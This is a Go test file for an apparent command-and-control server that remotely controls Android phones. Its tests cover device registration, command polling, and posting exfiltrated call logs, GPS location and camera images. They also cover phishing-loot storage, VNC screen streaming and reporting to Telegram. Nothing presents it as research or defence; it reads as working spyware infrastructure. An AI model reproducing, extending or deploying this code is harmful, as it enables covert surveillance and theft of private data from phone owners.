package c2

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/gorilla/websocket"
	"github.com/stretchr/testify/require"
	"wuzengo/internal/config"
	"wuzengo/pkg/models"
)

// mockRegistryForServer implements Registry for server tests.
type mockRegistryForServer struct {
	devices  map[string]*models.Device
	commands []*models.Command
	mu       sync.Mutex
}

func newMockRegistryForServer() *mockRegistryForServer {
	return &mockRegistryForServer{
		devices:  make(map[string]*models.Device),
		commands: make([]*models.Command, 0),
	}
}

func (m *mockRegistryForServer) CreateDevice(ctx context.Context, d *models.Device) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.devices[d.UUID] = d
	return nil
}

func (m *mockRegistryForServer) GetDevice(ctx context.Context, uuid string) (*models.Device, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	if d, ok := m.devices[uuid]; ok {
		return d, nil
	}
	return nil, ErrDeviceNotFound
}

func (m *mockRegistryForServer) UpdateDevice(ctx context.Context, d *models.Device) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.devices[d.UUID] = d
	return nil
}

func (m *mockRegistryForServer) DeleteDevice(ctx context.Context, uuid string) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	delete(m.devices, uuid)
	return nil
}

func (m *mockRegistryForServer) ListDevices(ctx context.Context) ([]*models.Device, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	result := make([]*models.Device, 0, len(m.devices))
	for _, d := range m.devices {
		result = append(result, d)
	}
	return result, nil
}

func (m *mockRegistryForServer) GetDeviceByThreadID(ctx context.Context, threadID int) (*models.Device, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	for _, d := range m.devices {
		if d.ThreadID == threadID {
			return d, nil
		}
	}
	return nil, ErrDeviceNotFound
}

func (m *mockRegistryForServer) CreateCommand(ctx context.Context, c *models.Command) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.commands = append(m.commands, c)
	return nil
}

func (m *mockRegistryForServer) GetPendingCommand(ctx context.Context, deviceID string) (*models.Command, error) {
	m.mu.Lock()
	defer m.mu.Unlock()
	for _, c := range m.commands {
		if c.DeviceID == deviceID && !c.Delivered {
			if c.ExpiresAt == 0 || c.ExpiresAt > time.Now().Unix() {
				return c, nil
			}
		}
	}
	return nil, ErrCommandNotFound
}

func (m *mockRegistryForServer) MarkCommandDelivered(ctx context.Context, commandID string) error {
	m.mu.Lock()
	defer m.mu.Unlock()
	for _, c := range m.commands {
		if c.ID == commandID {
			c.Delivered = true
			return nil
		}
	}
	return ErrCommandNotFound
}

func (m *mockRegistryForServer) CleanupExpiredCommands(ctx context.Context) error {
	return nil
}

func (m *mockRegistryForServer) GetStats(ctx context.Context) (map[string]int, error) {
	return map[string]int{}, nil
}

func (m *mockRegistryForServer) Close() error {
	return nil
}

func (m *mockRegistryForServer) StorePhishExfil(ctx context.Context, exfil *models.PhishExfil) error {
	return nil
}

// GetCreatedCommands returns all created commands for testing.
func (m *mockRegistryForServer) GetCreatedCommands() []*models.Command {
	m.mu.Lock()
	defer m.mu.Unlock()
	result := make([]*models.Command, len(m.commands))
	copy(result, m.commands)
	return result
}

// mockTelegramBotForServer implements BotInterface for testing.
type mockTelegramBotForServer struct {
	config *config.TelegramConfig
}

func newMockTelegramBotForServer() *mockTelegramBotForServer {
	return &mockTelegramBotForServer{
		config: &config.TelegramConfig{
			MainChatID: -100123456789,
		},
	}
}

func (m *mockTelegramBotForServer) StartPolling(ctx context.Context) error {
	return nil
}

func (m *mockTelegramBotForServer) SendToMainGroup(text string) error {
	return nil
}

func (m *mockTelegramBotForServer) SendLocation(chatID int64, lat, lon float64) error {
	return nil
}

func (m *mockTelegramBotForServer) SendPhoto(chatID int64, photo []byte) error {
	return nil
}

func (m *mockTelegramBotForServer) CreateForumTopic(name string) (int, error) {
	return 12345, nil
}

func (m *mockTelegramBotForServer) Config() *config.TelegramConfig {
	return m.config
}

// TestLegacyPoll_ReturnsCommand tests that GET /call?id=<uuid> returns a pending command.
func TestLegacyPoll_ReturnsCommand(t *testing.T) {
	ctx := context.Background()

	// Setup mock registry with device and pending command
	reg := newMockRegistryForServer()
	device := &models.Device{
		UUID:       "test-device-uuid",
		ThreadID:   12345,
		DeviceName: "Test Device",
		Brand:      "Test",
		Model:      "Test",
		SDKInt:     30,
		Status:     "online",
		Issued:     time.Now().Unix(),
		LastSeen:   time.Now().Unix(),
	}
	require.NoError(t, reg.CreateDevice(ctx, device))

	cmd := &models.Command{
		ID:        "cmd-test-1",
		DeviceID:  "test-device-uuid",
		Type:      models.CmdCallLog,
		CreatedAt: time.Now().Unix(),
		ExpiresAt: time.Now().Add(1 * time.Hour).Unix(),
		Delivered: false,
	}
	require.NoError(t, reg.CreateCommand(ctx, cmd))

	// Create test config
	cfg := &config.Config{
		Server: config.ServerConfig{
			Host:         "0.0.0.0",
			Port:         3000,
			MetricsPort:  9090,
			ReadTimeout:  30,
			WriteTimeout: 15,
			IdleTimeout:  60,
		},
	}

	// Create server
	bot := newMockTelegramBotForServer()
	srv, err := NewServer(cfg, reg, bot)
	require.NoError(t, err)

	// Test GET /call?id=test-device-uuid
	req := httptest.NewRequest(http.MethodGet, "/call?id=test-device-uuid", nil)
	w := httptest.NewRecorder()
	srv.Router().ServeHTTP(w, req)

	require.Equal(t, http.StatusOK, w.Code)

	var resp models.Command
	require.NoError(t, json.Unmarshal(w.Body.Bytes(), &resp))
	require.Equal(t, cmd.ID, resp.ID)
	require.Equal(t, cmd.DeviceID, resp.DeviceID)
	require.Equal(t, cmd.Type, resp.Type)
}

// TestLegacyExfil_AllTypes tests POST /call with various exfil types.
func TestLegacyExfil_AllTypes(t *testing.T) {
	ctx := context.Background()

	reg := newMockRegistryForServer()
	device := &models.Device{
		UUID:       "test-device-uuid",
		ThreadID:   12345,
		DeviceName: "Test Device",
		Brand:      "Test",
		Model:      "Test",
		SDKInt:     30,
		Status:     "online",
		Issued:     time.Now().Unix(),
		LastSeen:   time.Now().Unix(),
	}
	require.NoError(t, reg.CreateDevice(ctx, device))

	cfg := &config.Config{
		Server: config.ServerConfig{
			Host:         "0.0.0.0",
			Port:         3000,
			MetricsPort:  9090,
			ReadTimeout:  30,
			WriteTimeout: 15,
			IdleTimeout:  60,
		},
	}

	bot := newMockTelegramBotForServer()
	srv, err := NewServer(cfg, reg, bot)
	require.NoError(t, err)

	testCases := []struct {
		name       string
		exfilType  string
		payload    string
		wantStatus int
	}{
		{"type a (register)", "a", `{"id":"new-device","device":"New Device","brand":"Test","model":"Test","manufacturer":"Test","sdk_int":30,"os_version":"13","battery":100,"country":"US","ip":"192.168.1.1","android_id":"android-123","language":"en_US","timezone":"UTC"}`, http.StatusOK},
		{"type ac (new register)", "ac", `{"id":"new-device-2","device":"New Device 2","brand":"Test","model":"Test","manufacturer":"Test","sdk_int":30,"os_version":"13","battery":100,"country":"US","ip":"192.168.1.2","android_id":"android-456","language":"en_US","timezone":"UTC"}`, http.StatusOK},
		{"type t (text)", "t", `call log data`, http.StatusOK},
		{"type l (location)", "l", `{"lat":37.7749,"lon":-122.4194,"alt":10.0}`, http.StatusOK},
		{"type c (camera)", "c", `base64imagedata`, http.StatusOK},
	}

	for _, tc := range testCases {
		t.Run(tc.name, func(t *testing.T) {
			exfil := models.ExfilData{
				DeviceID: "test-device-uuid",
				Type:     models.ExfilType(tc.exfilType),
				Data:     tc.payload,
			}
			body, _ := json.Marshal(exfil)
			req := httptest.NewRequest(http.MethodPost, "/call", strings.NewReader(string(body)))
			req.Header.Set("Content-Type", "application/json")
			w := httptest.NewRecorder()
			srv.Router().ServeHTTP(w, req)

			require.Equal(t, tc.wantStatus, w.Code)
			var resp map[string]bool
			require.NoError(t, json.Unmarshal(w.Body.Bytes(), &resp))
			require.True(t, resp["success"])
		})
	}
}

// TestLegacyDashboardCommand tests POST /send queues command to device.
func TestLegacyDashboardCommand(t *testing.T) {
	ctx := context.Background()

	reg := newMockRegistryForServer()
	device := &models.Device{
		UUID:       "test-device-uuid",
		ThreadID:   12345,
		DeviceName: "Test Device",
		Brand:      "Test",
		Model:      "Test",
		SDKInt:     30,
		Status:     "online",
		Issued:     time.Now().Unix(),
		LastSeen:   time.Now().Unix(),
	}
	require.NoError(t, reg.CreateDevice(ctx, device))

	cfg := &config.Config{
		Server: config.ServerConfig{
			Host:         "0.0.0.0",
			Port:         3000,
			MetricsPort:  9090,
			ReadTimeout:  30,
			WriteTimeout: 15,
			IdleTimeout:  60,
		},
	}

	bot := newMockTelegramBotForServer()
	srv, err := NewServer(cfg, reg, bot)
	require.NoError(t, err)

	// POST /send with {id, message}
	body := `{"id":"test-device-uuid","message":"vnc"}`
	req := httptest.NewRequest(http.MethodPost, "/send", strings.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	w := httptest.NewRecorder()
	srv.Router().ServeHTTP(w, req)

	require.Equal(t, http.StatusOK, w.Code)

	// Verify command was queued
	cmds := reg.GetCreatedCommands()
	require.Len(t, cmds, 1)
	require.Equal(t, "test-device-uuid", cmds[0].DeviceID)
	require.Equal(t, models.CmdVNC, cmds[0].Type)
}

// TestAgentCommandsWS_Upgrade tests GET /api/v1/agent/commands WebSocket upgrade.
func TestAgentCommandsWS_Upgrade(t *testing.T) {
	ctx := context.Background()

	reg := newMockRegistryForServer()
	device := &models.Device{
		UUID:       "test-device-uuid",
		ThreadID:   12345,
		DeviceName: "Test Device",
		Brand:      "Test",
		Model:      "Test",
		SDKInt:     30,
		Status:     "online",
		Issued:     time.Now().Unix(),
		LastSeen:   time.Now().Unix(),
	}
	require.NoError(t, reg.CreateDevice(ctx, device))

	// Create a pending command
	cmd := &models.Command{
		ID:        "cmd-ws-test",
		DeviceID:  "test-device-uuid",
		Type:      models.CmdCallLog,
		CreatedAt: time.Now().Unix(),
		ExpiresAt: time.Now().Add(1 * time.Hour).Unix(),
		Delivered: false,
	}
	require.NoError(t, reg.CreateCommand(ctx, cmd))

	cfg := &config.Config{
		Server: config.ServerConfig{
			Host:         "0.0.0.0",
			Port:         3000,
			MetricsPort:  9090,
			ReadTimeout:  30,
			WriteTimeout: 15,
			IdleTimeout:  60,
		},
	}

	bot := newMockTelegramBotForServer()
	srv, err := NewServer(cfg, reg, bot)
	require.NoError(t, err)

	// Start test server
	ts := httptest.NewServer(srv.Router())
	defer ts.Close()

	// Convert http to ws URL
	wsURL := "ws" + strings.TrimPrefix(ts.URL, "http") + "/api/v1/agent/commands?id=test-device-uuid"

	// Connect WebSocket
	dialer := websocket.Dialer{}
	conn, _, err := dialer.Dial(wsURL, nil)
	require.NoError(t, err)
	defer conn.Close()

	// Read command from WebSocket
	_, message, err := conn.ReadMessage()
	require.NoError(t, err)

	var receivedCmd models.Command
	require.NoError(t, json.Unmarshal(message, &receivedCmd))
	require.Equal(t, cmd.ID, receivedCmd.ID)
	require.Equal(t, cmd.DeviceID, receivedCmd.DeviceID)
	require.Equal(t, cmd.Type, receivedCmd.Type)

	// Verify command was marked as delivered
	_, err = reg.GetPendingCommand(ctx, "test-device-uuid")
	require.Error(t, err) // Should be no pending commands now
}

// TestAgentVNCWS_Frames tests WebSocket VNC frame handling.
func TestAgentVNCWS_Frames(t *testing.T) {
	ctx := context.Background()

	reg := newMockRegistryForServer()
	device := &models.Device{
		UUID:       "test-device-vnc",
		ThreadID:   12346,
		DeviceName: "VNC Device",
		Brand:      "Test",
		Model:      "Test",
		SDKInt:     30,
		Status:     "online",
		Issued:     time.Now().Unix(),
		LastSeen:   time.Now().Unix(),
	}
	require.NoError(t, reg.CreateDevice(ctx, device))

	cfg := &config.Config{
		Server: config.ServerConfig{
			Host:         "0.0.0.0",
			Port:         3000,
			MetricsPort:  9090,
			ReadTimeout:  30,
			WriteTimeout: 15,
			IdleTimeout:  60,
		},
	}

	bot := newMockTelegramBotForServer()
	srv, err := NewServer(cfg, reg, bot)
	require.NoError(t, err)

	// Start test server
	ts := httptest.NewServer(srv.Router())
	defer ts.Close()

	// Convert http to ws URL
	wsURL := "ws" + strings.TrimPrefix(ts.URL, "http") + "/api/v1/agent/vnc?id=test-device-vnc"

	// Connect WebSocket
	dialer := websocket.Dialer{}
	conn, _, err := dialer.Dial(wsURL, nil)
	require.NoError(t, err)
	defer conn.Close()

	// Send a VNC frame (binary message)
	frame := models.VNCFrame{
		DeviceID:  "test-device-vnc",
		Image:     []byte("fake-image-data"),
		Width:     800,
		Height:    600,
		Timestamp: time.Now().Unix(),
	}
	frameData, err := json.Marshal(frame)
	require.NoError(t, err)

	err = conn.WriteMessage(websocket.BinaryMessage, frameData)
	require.NoError(t, err)

	// Give some time for processing
	time.Sleep(100 * time.Millisecond)

	// Verify hub has the client registered
	hub := srv.Hub()
	client, ok := hub.GetClient("test-device-vnc")
	require.True(t, ok)
	require.NotNil(t, client)
	require.Equal(t, "test-device-vnc", client.deviceID)
}
